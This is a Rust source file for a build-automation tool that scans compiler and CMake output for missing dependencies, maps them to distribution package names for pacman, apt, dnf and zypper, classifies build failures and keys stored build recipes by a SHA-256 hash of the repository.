//! Regex-based analysis of compiler output: missing headers,
//! pkg-config packages and CMake modules.

use crate::core::distro::DistroFamily;
use regex::Regex;
use serde::{Deserialize, Serialize};
use std::collections::{HashMap, HashSet};
use std::fs::{self, OpenOptions};
use std::io::{ErrorKind, Write};
use std::path::{Path, PathBuf};
use std::time::{Duration, Instant, SystemTime, UNIX_EPOCH};

/// Bundled starting knowledge base; local learnings extend it.
const DEFAULT_MAPPINGS: &str = include_str!("../../assets/default_mappings.json");
/// Libraries a distribution no longer offers. Deliberately a separate file:
/// `default_mappings.json` is a flat mapping.
const STUB_LIBRARIES: &str = include_str!("../../assets/stub_libraries.json");

/// Upper bounds for the learning file. They prevent unbounded growth; when
/// exceeded, the entries unused for the longest time are removed.
const MAX_LEARNED_PACKAGES: usize = 2000;
const MAX_NEGATIVE_ENTRIES: usize = 512;
const MAX_BUILD_FIXES: usize = 128;
const MAX_REPO_PROFILES: usize = 512;
const MAX_BUILD_RECIPES: usize = 512;
const MAX_DEP_ENTRIES: usize = 2000;
const MAX_DEP_SCORE: i32 = 5;
const MIN_DEP_SCORE: i32 = -1;

#[derive(Debug, Clone, PartialEq, Eq, Hash)]
pub enum MissingDep {
    Header(String),
    PkgConfig(String),
    CMakeModule(String),
    Tool(String),
    /// Linker error `cannot find -l<name>` (soname without a development file).
    Library(String),
    /// A CMake finder reports a broken or empty version although the package
    /// is installed. That is not a missing package.
    FinderBroken(String),
}

impl MissingDep {
    pub fn label(&self) -> String {
        match self {
            MissingDep::Header(h) => format!("header '{}'", h),
            MissingDep::PkgConfig(p) => format!("pkg-config '{}'", p),
            MissingDep::CMakeModule(m) => format!("CMake module '{}'", m),
            MissingDep::Tool(t) => format!("tool '{}'", t),
            MissingDep::Library(l) => format!("library 'lib{}.so'", l),
            MissingDep::FinderBroken(m) => {
                format!("CMake finder '{}' with a broken version probe", m)
            }
        }
    }

    pub fn is_finder_broken(&self) -> bool {
        matches!(self, MissingDep::FinderBroken(_))
    }

    /// Search term for the package manager: always lowercase, since Linux
    /// package names practically never contain uppercase (`Boost` -> `boost`).
    /// Original name from the compiler output (with capitalization).
    pub fn raw_name(&self) -> &str {
        match self {
            MissingDep::Header(h) => h,
            MissingDep::PkgConfig(p)
            | MissingDep::CMakeModule(p)
            | MissingDep::Tool(p)
            | MissingDep::Library(p)
            | MissingDep::FinderBroken(p) => p,
        }
    }

    pub fn search_term(&self) -> String {
        match self {
            // A header can carry a directory. A clear library directory
            // (`fmt/base.h`, `boost/...`, `openssl/sha.h`) names the package
            // better than a generic basename; `GL/glu.h` and system namespaces
            // stay with the stem.
            MissingDep::Header(h) => header_search_term(h),
            MissingDep::PkgConfig(p) | MissingDep::CMakeModule(p) => p
                .trim_end_matches("-config")
                .trim_end_matches("Config")
                .to_ascii_lowercase(),
            MissingDep::Tool(t) | MissingDep::Library(t) => t.to_ascii_lowercase(),
            MissingDep::FinderBroken(m) => m.to_ascii_lowercase(),
        }
    }
}

/// A finder/version error must not downgrade an already verified mapping:
/// the package is installed, the project's find mechanism is broken.
/// True when the first path component is a real library directory rather
/// than a generic system namespace. Punctuation (`gtk-3.0`), all-uppercase
/// (`GL`) and standard include namespaces stay with the header stem.
fn header_directory_name(dir: &str) -> bool {
    let lower = dir.to_ascii_lowercase();
    if [
        "usr",
        "include",
        "sys",
        "linux",
        "bits",
        "c++",
        "asm",
        "net",
        "arpa",
        "gl",
        "x86_64-linux-gnu",
        "i386-linux-gnu",
        "aarch64-linux-gnu",
    ]
    .contains(&lower.as_str())
    {
        return false;
    }
    let simple = dir
        .chars()
        .all(|c| c.is_ascii_alphanumeric() || c == '_' || c == '+');
    let has_lower = dir.chars().any(|c| c.is_ascii_lowercase());
    simple && has_lower
}

fn header_search_term(header: &str) -> String {
    let mut parts = header.split('/');
    let first = parts.next().unwrap_or(header);
    let has_dir = parts.next().is_some();
    if has_dir && header_directory_name(first) {
        return first.to_ascii_lowercase();
    }
    let base = header.rsplit('/').next().unwrap_or(header);
    let stem = base.rsplit_once('.').map(|(name, _)| name).unwrap_or(base);
    stem.to_ascii_lowercase()
}

pub fn should_penalize_mapping(dep: &MissingDep) -> bool {
    !dep.is_finder_broken()
}

/// Generic knowledge base: map CMake module and pkg-config names to the
/// matching distribution packages. This is explicitly *not* a project- or
/// application-specific special case: every entry applies to all projects that
/// use this library. Unknown names fall back to the name itself and are
/// verified afterwards.
/// Distributes the `family:Module` configuration table once and in lowercase.
/// It is the shared source; the `match` list further below remains only as a
/// fallback for names that are still missing there.
fn mapping_table() -> &'static std::collections::HashMap<String, String> {
    static TABLE: std::sync::OnceLock<std::collections::HashMap<String, String>> =
        std::sync::OnceLock::new();
    TABLE.get_or_init(|| {
        let raw: std::collections::HashMap<String, String> =
            serde_json::from_str(DEFAULT_MAPPINGS).unwrap_or_default();
        raw.into_iter()
            .map(|(key, value)| (key.to_ascii_lowercase(), value))
            .collect()
    })
}

/// Family key from the package manager name.
fn family_key_for_manager(package_manager: &str) -> Option<&'static str> {
    match package_manager {
        "pacman" => Some("arch"),
        "apt" => Some("debian"),
        "dnf" => Some("fedora"),
        "zypper" => Some("suse"),
        _ => None,
    }
}

pub fn distro_package_name(name: &str, package_manager: &str) -> Option<&'static str> {
    if let Some(family) = family_key_for_manager(package_manager) {
        let key = format!("{}:{}", family, name.to_ascii_lowercase());
        if let Some(package) = mapping_table().get(&key) {
            return Some(package.as_str());
        }
    }
    match (package_manager, name.to_ascii_lowercase().as_str()) {
        ("pacman", "boost") | ("pacman", "boost_include_dir") => Some("boost"),
        ("pacman", "glew") => Some("glew"),
        ("pacman", "glfw") | ("pacman", "glfw3") => Some("glfw"),
        ("pacman", "tbb") => Some("tbb"),
        ("pacman", "opencv") => Some("opencv"),
        ("pacman", "freetype") => Some("freetype2"),
        ("pacman", "expat") => Some("expat"),
        ("pacman", "bzip2") => Some("bzip2"),
        ("pacman", "liblzma") | ("pacman", "lzma") => Some("xz"),
        ("pacman", "gtk2") => Some("gtk2"),
        ("pacman", "gtk3") => Some("gtk3"),
        ("pacman", "webkit2gtk") => Some("webkit2gtk"),
        ("pacman", "cereal") => Some("cereal"),
        ("pacman", "qhull") => Some("qhull"),
        ("pacman", "nlopt") => Some("nlopt"),
        ("pacman", "assimp") => Some("assimp"),
        ("pacman", "ffmpeg") => Some("ffmpeg"),
        ("pacman", "eigen3") | ("pacman", "eigen") => Some("eigen"),
        ("pacman", "openssl") | ("pacman", "ssl") => Some("openssl"),
        ("pacman", "curl") | ("pacman", "libcurl") => Some("curl"),
        ("pacman", "zlib") => Some("zlib"),
        ("pacman", "jpeg") => Some("libjpeg-turbo"),
        ("pacman", "png") | ("pacman", "libpng") => Some("libpng"),
        ("pacman", "opengl") => Some("libglvnd"),
        ("pacman", "wxwidgets") => Some("wxwidgets-gtk3"),
        ("pacman", "curses") | ("pacman", "ncurses") => Some("ncurses"),

        ("apt", "boost") | ("apt", "boost_include_dir") => Some("libboost-all-dev"),
        ("apt", "glew") => Some("libglew-dev"),
        ("apt", "glfw") | ("apt", "glfw3") => Some("libglfw3-dev"),
        ("apt", "tbb") => Some("libtbb-dev"),
        ("apt", "opencv") => Some("libopencv-dev"),
        ("apt", "freetype") => Some("libfreetype-dev"),
        ("apt", "expat") => Some("libexpat1-dev"),
        ("apt", "bzip2") => Some("libbz2-dev"),
        ("apt", "liblzma") | ("apt", "lzma") => Some("liblzma-dev"),
        ("apt", "gtk2") => Some("libgtk2.0-dev"),
        ("apt", "gtk3") => Some("libgtk-3-dev"),
        ("apt", "webkit2gtk") => Some("libwebkit2gtk-4.0-dev"),
        ("apt", "cereal") => Some("libcereal-dev"),
        ("apt", "qhull") => Some("libqhull-dev"),
        ("apt", "nlopt") => Some("libnlopt-dev"),
        ("apt", "assimp") => Some("libassimp-dev"),
        ("apt", "ffmpeg") => Some("libavformat-dev"),
        ("apt", "eigen3") | ("apt", "eigen") => Some("libeigen3-dev"),
        ("apt", "openssl") | ("apt", "ssl") => Some("libssl-dev"),
        ("apt", "curl") | ("apt", "libcurl") => Some("libcurl4-openssl-dev"),
        ("apt", "zlib") => Some("zlib1g-dev"),
        ("apt", "jpeg") => Some("libjpeg-dev"),
        ("apt", "png") | ("apt", "libpng") => Some("libpng-dev"),
        ("apt", "opengl") => Some("libgl-dev"),
        ("apt", "wxwidgets") => Some("libwxgtk3.2-dev"),
        ("apt", "curses") | ("apt", "ncurses") => Some("libncurses-dev"),

        ("dnf", "boost") | ("dnf", "boost_include_dir") => Some("boost-devel"),
        ("dnf", "glew") => Some("glew-devel"),
        ("dnf", "glfw") | ("dnf", "glfw3") => Some("glfw-devel"),
        ("dnf", "tbb") => Some("tbb-devel"),
        ("dnf", "opencv") => Some("opencv-devel"),
        ("dnf", "freetype") => Some("freetype-devel"),
        ("dnf", "expat") => Some("expat-devel"),
        ("dnf", "bzip2") => Some("bzip2-devel"),
        ("dnf", "liblzma") | ("dnf", "lzma") => Some("xz-devel"),
        ("dnf", "gtk2") => Some("gtk2-devel"),
        ("dnf", "gtk3") => Some("gtk3-devel"),
        ("dnf", "webkit2gtk") => Some("webkit2gtk3-devel"),
        ("dnf", "cereal") => Some("cereal-devel"),
        ("dnf", "qhull") => Some("qhull-devel"),
        ("dnf", "nlopt") => Some("nlopt-devel"),
        ("dnf", "assimp") => Some("assimp-devel"),
        ("dnf", "ffmpeg") => Some("ffmpeg-devel"),
        ("dnf", "eigen3") | ("dnf", "eigen") => Some("eigen3-devel"),
        ("dnf", "openssl") | ("dnf", "ssl") => Some("openssl-devel"),
        ("dnf", "curl") | ("dnf", "libcurl") => Some("libcurl-devel"),
        ("dnf", "zlib") => Some("zlib-devel"),
        ("dnf", "jpeg") => Some("libjpeg-turbo-devel"),
        ("dnf", "png") | ("dnf", "libpng") => Some("libpng-devel"),
        ("dnf", "opengl") => Some("mesa-libGL-devel"),
        ("dnf", "wxwidgets") => Some("wxGTK-devel"),
        ("dnf", "curses") | ("dnf", "ncurses") => Some("ncurses-devel"),

        ("zypper", "boost") | ("zypper", "boost_include_dir") => Some("boost-devel"),
        ("zypper", "glew") => Some("glew-devel"),
        ("zypper", "glfw") | ("zypper", "glfw3") => Some("libglfw3-devel"),
        ("zypper", "tbb") => Some("tbb-devel"),
        ("zypper", "opencv") => Some("opencv-devel"),
        ("zypper", "freetype") => Some("freetype2-devel"),
        ("zypper", "expat") => Some("libexpat-devel"),
        ("zypper", "bzip2") => Some("libbz2-devel"),
        ("zypper", "liblzma") | ("zypper", "lzma") => Some("liblzma-devel"),
        ("zypper", "gtk2") => Some("gtk2-devel"),
        ("zypper", "gtk3") => Some("gtk3-devel"),
        ("zypper", "webkit2gtk") => Some("webkit2gtk3-devel"),
        ("zypper", "cereal") => Some("cereal-devel"),
        ("zypper", "qhull") => Some("qhull-devel"),
        ("zypper", "nlopt") => Some("nlopt-devel"),
        ("zypper", "assimp") => Some("assimp-devel"),
        ("zypper", "ffmpeg") => Some("ffmpeg-devel"),
        ("zypper", "eigen3") | ("zypper", "eigen") => Some("eigen3-devel"),
        ("zypper", "openssl") | ("zypper", "ssl") => Some("libopenssl-devel"),
        ("zypper", "zlib") => Some("zlib-devel"),
        ("zypper", "curl") | ("zypper", "libcurl") => Some("libcurl-devel"),
        ("zypper", "jpeg") => Some("libjpeg-devel"),
        ("zypper", "png") | ("zypper", "libpng") => Some("libpng-devel"),
        ("zypper", "opengl") => Some("libGL-devel"),
        ("zypper", "wxwidgets") => Some("wxWidgets-devel"),
        ("zypper", "curses") | ("zypper", "ncurses") => Some("ncurses-devel"),
        _ => None,
    }
}

/// Pull the first usable package name from a package search command's output.
pub fn packages_from_search(output: &str, term: &str, package_manager: &str) -> Vec<String> {
    let mut packages: Vec<String> = Vec::new();
    for line in output.lines() {
        let line = line.trim();
        if line.is_empty() {
            continue;
        }
        let name = match package_manager {
            // `apt-cache search` yields "name - description", `apt-file search`
            // instead "name: /path". Both forms must stay parseable.
            "apt" => match line.split_once(": /") {
                Some((head, _)) => head.trim().to_string(),
                None => line
                    .split_once(" - ")
                    .map(|(head, _)| head.trim())
                    .unwrap_or(line)
                    .to_string(),
            },
            "pacman" => {
                if let Some((head, _)) = line.split_once(':') {
                    head.rsplit('/').next().unwrap_or(head).to_string()
                } else if line.contains('/') {
                    continue; // pure file path from pacman -Fq
                } else {
                    line.to_string()
                }
            }
            "dnf" => match dnf_package_name(line) {
                Some(name) => name,
                None => continue,
            },
            "zypper" => match zypper_package_name(line) {
                Some(name) => name,
                None => continue,
            },
            _ => line.split_whitespace().next().unwrap_or("").to_string(),
        };
        let name = name.trim().to_ascii_lowercase();
        if valid_package_name(&name)
            && package_name_matches(&name, term)
            && !packages.contains(&name)
        {
            packages.push(name);
        }
    }
    // Exact name first, then prefix (also lib<term>), then suffix.
    // Within a rank the order of the package manager output stays.
    let term = term.to_ascii_lowercase();
    let rank = |name: &str| -> u8 {
        if name == term {
            0
        } else if name.starts_with(&term) || name.starts_with(&format!("lib{term}")) {
            1
        } else if name.ends_with(&term) {
            2
        } else {
            3
        }
    };
    packages.sort_by_key(|name| rank(name));
    packages
}

/// File name of a build stub if the distribution no longer offers this
/// library for this family (`family:linker_name` -> file name).
pub fn stub_library_file(family: &str, library: &str) -> Option<String> {
    let table: HashMap<String, String> = serde_json::from_str(STUB_LIBRARIES).ok()?;
    let key = format!("{}:{}", family.to_ascii_lowercase(), library);
    table.get(&key).cloned()
}

/// First hit of the generic search. The full list is provided by
/// `packages_from_search`; several packages can share the same name part.
#[cfg(test)]
pub fn package_from_search(output: &str, term: &str, package_manager: &str) -> Option<String> {
    packages_from_search(output, term, package_manager)
        .into_iter()
        .next()
}

/// Read package names from a `zypper` table row
/// (`   | libfoo-devel | description | package`).
fn zypper_package_name(line: &str) -> Option<String> {
    let trimmed = line.trim();
    let lower = trimmed.to_ascii_lowercase();
    // Status lines and table decoration are not package names.
    for prefix in [
        "loading repository data",
        "reading installed packages",
        "refreshing service",
        "retrieving repository",
        "building repository",
    ] {
        if lower.starts_with(prefix) {
            return None;
        }
    }
    if lower.ends_with("not in the repository") {
        return None;
    }
    if trimmed
        .chars()
        .all(|ch| matches!(ch, '-' | '+' | '=' | '|' | ' '))
    {
        return None;
    }
    let name = if trimmed.contains('|') {
        let cell = trimmed.split('|').nth(1)?.trim();
        // Table header: `S | Name | Summary | Type`.
        if cell.eq_ignore_ascii_case("name") {
            return None;
        }
        cell
    } else {
        trimmed.split_whitespace().next()?
    };
    if name.is_empty() {
        None
    } else {
        Some(name.to_string())
    }
}

/// Read package names from a `dnf` line. `dnf provides` yields
/// `name-version-release.arch : description`, `dnf search` instead
/// `name.arch<TAB>description`.
fn dnf_package_name(line: &str) -> Option<String> {
    let token = line.split_whitespace().next()?.trim();
    if token.is_empty() {
        return None;
    }
    // Epoch prefix: `1:foo-1.0-1.x86_64` -> `foo-1.0-1.x86_64`
    let token = match token.rsplit_once(':') {
        Some((epoch, rest)) if !epoch.is_empty() && epoch.chars().all(|c| c.is_ascii_digit()) => {
            rest
        }
        _ => token,
    };
    let arches = [
        "x86_64", "noarch", "i686", "i386", "aarch64", "ppc64le", "s390x", "armv7hl",
    ];
    let mut name = token.to_string();
    for arch in arches {
        if let Some(stripped) = name.strip_suffix(&format!(".{}", arch)) {
            name = stripped.to_string();
            break;
        }
    }
    let parts: Vec<&str> = name.split('-').collect();
    if parts.len() >= 3
        && parts[parts.len() - 1]
            .chars()
            .next()
            .map(|c| c.is_ascii_digit())
            .unwrap_or(false)
    {
        // Cut off version and release.
        name = parts[..parts.len() - 2].join("-");
    }
    if name.is_empty() {
        None
    } else {
        Some(name)
    }
}

/// Checks whether a package name really belongs to the search term. Pure
/// substring hits are too fuzzy (`ecm` also sits inside other names).
/// The term must be at the start or end (including a `lib` prefix); hits in
/// the middle of a name are too fuzzy.
fn package_name_matches(name: &str, term: &str) -> bool {
    if name == term {
        return true;
    }
    if name.starts_with(term) || name.starts_with(&format!("lib{}", term)) {
        return true;
    }
    if name.ends_with(term) {
        return true;
    }
    // Module names like `libiniparser` map to packages like `iniparser-devel`.
    if let Some(stripped) = term.strip_prefix("lib") {
        if stripped.len() >= 3 && (name.starts_with(stripped) || name.ends_with(stripped)) {
            return true;
        }
    }
    // The search term contains the package name, for example `libpng` -> `png`.
    term.ends_with(name) && name.len() >= 3
}

/// Stable kind label of a dependency for the learning key.
pub fn dependency_kind(dep: &MissingDep) -> &'static str {
    match dep {
        MissingDep::Header(_) => "header",
        MissingDep::PkgConfig(_) => "pkg_config",
        MissingDep::CMakeModule(_) => "cmake_module",
        MissingDep::Tool(_) => "tool",
        MissingDep::Library(_) => "soname",
        MissingDep::FinderBroken(_) => "finder_broken",
    }
}

fn negative_key(family: &str, package: &str) -> String {
    format!("{}|{}", family, package.to_ascii_lowercase())
}

/// Stable identifier of a dependency within a build.
pub fn dependency_id(dep: &MissingDep) -> String {
    format!(
        "{}|{}",
        dependency_kind(dep),
        dep.raw_name().to_ascii_lowercase()
    )
}

fn dependency_key(family: &str, dep: &MissingDep) -> String {
    format!(
        "{}|{}|{}",
        family,
        dependency_kind(dep),
        dep.raw_name().to_ascii_lowercase()
    )
}

fn legacy_dependency_key(family: &str, dep: &MissingDep) -> String {
    format!("{}|unknown|{}", family, dep.raw_name().to_ascii_lowercase())
}

/// Rough classification of a failed build. It decides whether further
/// package installations can help at all.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum FailureKind {
    Dependency,
    FinderBroken,
    VersionMismatch,
    Vendored,
    SourceCode,
    Packaging,
    /// The build script produced no package (`__GIT2PKG_NO_ARTIFACT__`).
    NoArtifact,
    /// The package contains no binaries (`__GIT2PKG_EMPTY_PACKAGE__`).
    EmptyPackage,
    /// The distribution toolchain is older than the project's MSRV.
    Toolchain,
    /// The project asks for a library build variant (static) that the target
    /// distribution does not ship.
    BuildVariant,
    Unknown,
}

impl FailureKind {
    /// Short note on whether further package installations help at all.
    pub fn hint(self) -> &'static str {
        match self {
            FailureKind::EmptyPackage => {
                "no binaries were packaged - check the install prefix and install rules"
            }
            FailureKind::NoArtifact => "the build finished without producing a package file",
            FailureKind::Toolchain => {
                "the distribution toolchain is older than the project requires"
            }
            FailureKind::BuildVariant => {
                "the project requires a library build variant the distribution does not ship"
            }
            FailureKind::Packaging => "the packaging step itself failed",
            FailureKind::SourceCode => "the source code rejected the compiler settings",
            FailureKind::Vendored => "the project expects a bundled dependency",
            FailureKind::VersionMismatch => "a library version does not match",
            FailureKind::FinderBroken => "the project's version probe is broken",
            FailureKind::Dependency | FailureKind::Unknown => "installing packages cannot help",
        }
    }

    pub fn label(self) -> &'static str {
        match self {
            FailureKind::Dependency => "dependency error",
            FailureKind::FinderBroken => "CMake finder/version probe error",
            FailureKind::VersionMismatch => "version/ABI mismatch",
            FailureKind::Vendored => "bundled dependency error",
            FailureKind::SourceCode => "source-code/compiler error",
            FailureKind::Packaging => "packaging error",
            FailureKind::NoArtifact => "build produced no package",
            FailureKind::EmptyPackage => "package contains no binaries",
            FailureKind::Toolchain => "rustc toolchain too old for the project",
            FailureKind::BuildVariant => "static library variant unavailable",
            FailureKind::Unknown => "unknown error",
        }
    }
}

/// The project's MSRV is above the distribution's rustc version.
fn is_toolchain_too_old(output: &str) -> bool {
    let lower = output.to_ascii_lowercase();
    if lower.contains("lock file version") && lower.contains("next-lockfile-bump") {
        return true;
    }
    if lower.contains("edition2024") && lower.contains("not stabilized in this version of cargo") {
        return true;
    }
    lower.contains("is not supported by the following packages")
        || lower.contains("requires rustc ")
        || lower.contains("minimum supported rust version")
        || lower.contains("unsupported rust version")
}

/// First line of a CMake error message including its core statement.
///
/// When no package installation helps anymore, exactly this line is the
/// cause; it belongs in the summary instead of a meaningless "unknown".
pub fn first_cmake_error(output: &str) -> Option<String> {
    let mut lines = output.lines().map(str::trim);
    while let Some(line) = lines.next() {
        if !line.starts_with("CMake Error") {
            continue;
        }
        let mut text = line.to_string();
        // The next non-empty lines name the actual reason.
        for _ in 0..3 {
            let Some(next) = lines.next() else { break };
            if next.is_empty() || next.starts_with("Call Stack") {
                break;
            }
            text.push(' ');
            text.push_str(next);
            if text.len() > 300 {
                break;
            }
        }
        return Some(text);
    }
    None
}

/// A CMake library config rejected every library because the project asks for
/// the static variant. Boost's config mode reports this as "No suitable build
/// variant has been found" and lists the shared library it tried. Distributions
/// such as openSUSE ship no static Boost at all, so more packages cannot help.
fn is_static_variant_conflict(output: &str) -> bool {
    let lower = output.to_ascii_lowercase();
    lower.contains("no suitable build variant has been found")
        || (lower.contains("boost_use_static_libs")
            && lower.contains("has been tried and rejected"))
}

/// Did a project build script only print its usage and stop?
///
/// Some scripts do nothing without flags and exit successfully, which looks like
/// a finished build that simply produced no files. The caller uses this to say
/// why it moves on instead of packaging leftovers.
pub fn printed_usage(output: &str) -> bool {
    output.lines().any(|line| {
        let lower = line.to_ascii_lowercase();
        lower.contains("usage:") || lower.trim_start().starts_with("usage ")
    })
}

pub fn classify_failure(output: &str) -> FailureKind {
    // Markers from the generated package script take precedence: they describe
    // the state exactly, while text patterns are only circumstantial evidence.
    if output.contains("__GIT2PKG_NO_ARTIFACT__") {
        return FailureKind::NoArtifact;
    }
    if output.contains("__GIT2PKG_EMPTY_PACKAGE__") {
        return FailureKind::EmptyPackage;
    }
    if is_toolchain_too_old(output) {
        return FailureKind::Toolchain;
    }
    if is_static_variant_conflict(output) {
        return FailureKind::BuildVariant;
    }
    if detect_abi_mismatch(output).is_some() {
        return FailureKind::VersionMismatch;
    }
    let deps = analyze_output(output);
    if !deps.is_empty() {
        if !detect_finder_issues(output).is_empty() && deps.iter().all(MissingDep::is_finder_broken)
        {
            return FailureKind::FinderBroken;
        }
        return FailureKind::Dependency;
    }
    let lower = output.to_ascii_lowercase();
    if lower.contains("bad exit status from")
        || lower.contains("dpkg-deb: error")
        || lower.contains("rpmbuild")
        || lower.contains("makepkg")
    {
        return FailureKind::Packaging;
    }
    // Only real conflicts: "checking ... is at least version ... yes" is
    // a successful configure check and not a version conflict.
    if lower.contains("but at least")
        || lower.contains("requires at least version")
        || lower.contains("version mismatch")
    {
        return FailureKind::VersionMismatch;
    }
    if lower.contains("using bundled") || lower.contains("no_default_path") {
        return FailureKind::Vendored;
    }
    if is_compiler_too_old(output) {
        return FailureKind::SourceCode;
    }
    if lower.contains("no cmake_cxx_compiler")
        || lower.contains("no cmake_c_compiler")
        || lower.contains("compiler could not be found")
    {
        return FailureKind::SourceCode;
    }
    if lower.contains("undefined reference to")
        || lower.contains("collect2: error")
        || lower.contains("ld returned")
        || lower.contains("compilation terminated")
        || lower.contains("error: expected")
        || lower.contains("error: no matching")
        || lower.contains("error: invalid")
        || lower.contains("implicit declaration of function")
    {
        return FailureKind::SourceCode;
    }
    FailureKind::Unknown
}

/// Detects fatal ABI/bundled finder conflicts where further package
/// installations cannot help.
pub fn detect_abi_mismatch(output: &str) -> Option<String> {
    let lower = output.to_ascii_lowercase();
    // Only real conflicts: "not found" or an empty version probe is a missing
    // dependency and must not abort the resolution.
    if lower.contains("incompatible abi") || lower.contains("abi version mismatch") {
        return Some(
            "installed library has an incompatible ABI or the project's bundled find module rejects it"
                .to_string(),
        );
    }
    None
}

/// Short key for the knowledge database, for example `arch` or `debian`.
pub fn family_key(family: &DistroFamily) -> &'static str {
    match family {
        DistroFamily::Arch => "arch",
        DistroFamily::Debian => "debian",
        DistroFamily::Fedora => "fedora",
        DistroFamily::Suse => "suse",
        DistroFamily::Unknown => "unknown",
    }
}

/// Normalizes a Git URL so that the profile hash stays stable.
fn normalize_repo_url(url: &str) -> String {
    let mut value = url.trim().to_ascii_lowercase();
    for prefix in ["https://", "http://", "git://", "ssh://"] {
        if let Some(rest) = value.strip_prefix(prefix) {
            value = rest.to_string();
            break;
        }
    }
    if let Some(at) = value.find('@') {
        value = value[at + 1..].to_string();
    }
    while value.ends_with('/') {
        value.pop();
    }
    if value.ends_with(".git") {
        value.truncate(value.len() - 4);
    }
    value
}

/// SHA-256 of the normalized repository name - without another dependency.
fn sha256_hex(input: &str) -> String {
    const K: [u32; 64] = [
        0x428a2f98, 0x71374491, 0xb5c0fbcf, 0xe9b5dba5, 0x3956c25b, 0x59f111f1, 0x923f82a4,
        0xab1c5ed5, 0xd807aa98, 0x12835b01, 0x243185be, 0x550c7dc3, 0x72be5d74, 0x80deb1fe,
        0x9bdc06a7, 0xc19bf174, 0xe49b69c1, 0xefbe4786, 0x0fc19dc6, 0x240ca1cc, 0x2de92c6f,
        0x4a7484aa, 0x5cb0a9dc, 0x76f988da, 0x983e5152, 0xa831c66d, 0xb00327c8, 0xbf597fc7,
        0xc6e00bf3, 0xd5a79147, 0x06ca6351, 0x14292967, 0x27b70a85, 0x2e1b2138, 0x4d2c6dfc,
        0x53380d13, 0x650a7354, 0x766a0abb, 0x81c2c92e, 0x92722c85, 0xa2bfe8a1, 0xa81a664b,
        0xc24b8b70, 0xc76c51a3, 0xd192e819, 0xd6990624, 0xf40e3585, 0x106aa070, 0x19a4c116,
        0x1e376c08, 0x2748774c, 0x34b0bcb5, 0x391c0cb3, 0x4ed8aa4a, 0x5b9cca4f, 0x682e6ff3,
        0x748f82ee, 0x78a5636f, 0x84c87814, 0x8cc70208, 0x90befffa, 0xa4506ceb, 0xbef9a3f7,
        0xc67178f2,
    ];
    let mut message = normalize_repo_url(input).into_bytes();
    let bit_len = (message.len() as u64).saturating_mul(8);
    message.push(0x80);
    while message.len() % 64 != 56 {
        message.push(0);
    }
    message.extend_from_slice(&bit_len.to_be_bytes());

    let mut h: [u32; 8] = [
        0x6a09e667, 0xbb67ae85, 0x3c6ef372, 0xa54ff53a, 0x510e527f, 0x9b05688c, 0x1f83d9ab,
        0x5be0cd19,
    ];
    for chunk in message.as_chunks::<64>().0 {
        let mut w = [0u32; 64];
        for (index, word) in w[..16].iter_mut().enumerate() {
            *word = u32::from_be_bytes([
                chunk[index * 4],
                chunk[index * 4 + 1],
                chunk[index * 4 + 2],
                chunk[index * 4 + 3],
            ]);
        }
        for index in 16..64 {
            let s0 = w[index - 15].rotate_right(7)
                ^ w[index - 15].rotate_right(18)
                ^ (w[index - 15] >> 3);
            let s1 = w[index - 2].rotate_right(17)
                ^ w[index - 2].rotate_right(19)
                ^ (w[index - 2] >> 10);
            w[index] = w[index - 16]
                .wrapping_add(s0)
                .wrapping_add(w[index - 7])
                .wrapping_add(s1);
        }
        let (mut a, mut b, mut c, mut d) = (h[0], h[1], h[2], h[3]);
        let (mut e, mut f, mut g, mut hh) = (h[4], h[5], h[6], h[7]);
        for index in 0..64 {
            let s1 = e.rotate_right(6) ^ e.rotate_right(11) ^ e.rotate_right(25);
            let choice = (e & f) ^ ((!e) & g);
            let t1 = hh
                .wrapping_add(s1)
                .wrapping_add(choice)
                .wrapping_add(K[index])
                .wrapping_add(w[index]);
            let s0 = a.rotate_right(2) ^ a.rotate_right(13) ^ a.rotate_right(22);
            let majority = (a & b) ^ (a & c) ^ (b & c);
            let t2 = s0.wrapping_add(majority);
            hh = g;
            g = f;
            f = e;
            e = d.wrapping_add(t1);
            d = c;
            c = b;
            b = a;
            a = t1.wrapping_add(t2);
        }
        h[0] = h[0].wrapping_add(a);
        h[1] = h[1].wrapping_add(b);
        h[2] = h[2].wrapping_add(c);
        h[3] = h[3].wrapping_add(d);
        h[4] = h[4].wrapping_add(e);
        h[5] = h[5].wrapping_add(f);
        h[6] = h[6].wrapping_add(g);
        h[7] = h[7].wrapping_add(hh);
    }
    h.iter().map(|word| format!("{word:08x}")).collect()
}

fn repo_profile_key(url: &str) -> String {
    sha256_hex(url)
}

/// Anonymous, stable key for a repository (without a plain-text name).
pub fn repo_hash(url: &str) -> String {
    repo_profile_key(url)
}

/// Storage keys for a project, from the most specific to the most general.
/// Recipe key of one exact track composition. A recipe learned from a project
/// with a web frontend is stored only for that composition, so a project
/// without the frontend track never sees its packages.
fn signature_recipe_key(signature: &str, tracks: &str, family: &str) -> String {
    if tracks.is_empty() {
        format!("sig:{signature}:{family}")
    } else {
        format!("sig:{signature}|tracks:{tracks}:{family}")
    }
}

fn track_recipe_key(tracks: &str, family: &str) -> Option<String> {
    if tracks.is_empty() {
        None
    } else {
        Some(format!("tracks:{tracks}:{family}"))
    }
}

/// A recipe may only be used when every track it was learned with exists in the
/// current project. The caller passes all subset keys, most specific first.
fn recipe_tracks_allowed(recipe_tracks: &str, current_tracks: &[String]) -> bool {
    recipe_tracks.is_empty()
        || current_tracks.is_empty()
        || current_tracks.iter().any(|key| key == recipe_tracks)
}

fn recipe_key_chain(
    url: &str,
    signature: &str,
    family: &str,
    track_keys: &[String],
) -> Vec<String> {
    let mut keys = vec![format!("repo:{}:{}", repo_hash(url), family)];
    for track in track_keys {
        let key = signature_recipe_key(signature, track, family);
        if !keys.contains(&key) {
            keys.push(key);
        }
        if let Some(key) = track_recipe_key(track, family) {
            if !keys.contains(&key) {
                keys.push(key);
            }
        }
    }
    // Pre-track recipes stay visible for the "refresh outdated recipe" report;
    // they are never applied because their schema differs after a bump.
    let legacy = format!("sig:{signature}:{family}");
    if !keys.contains(&legacy) {
        keys.push(legacy);
    }
    keys
}

/// Only compiled build systems are profiled for incomplete packages.
pub fn is_compiled_build_system(label: &str) -> bool {
    let value = label.to_ascii_lowercase();
    [
        "cmake",
        "cargo",
        "rust",
        "meson",
        "ninja",
        "make",
        "qmake",
        "go",
        "autotools",
    ]
    .iter()
    .any(|name| value.contains(name))
}

/// Schema of stored build recipes. Bump it whenever the build or packaging
/// logic changes in a way that invalidates earlier recipes: every stored
/// recipe with another value is ignored once and rewritten by the next
/// successful build.
pub const RECIPE_SCHEMA_VERSION: u32 = 20;

/// Successful, generic build method for a repo or a structure class.
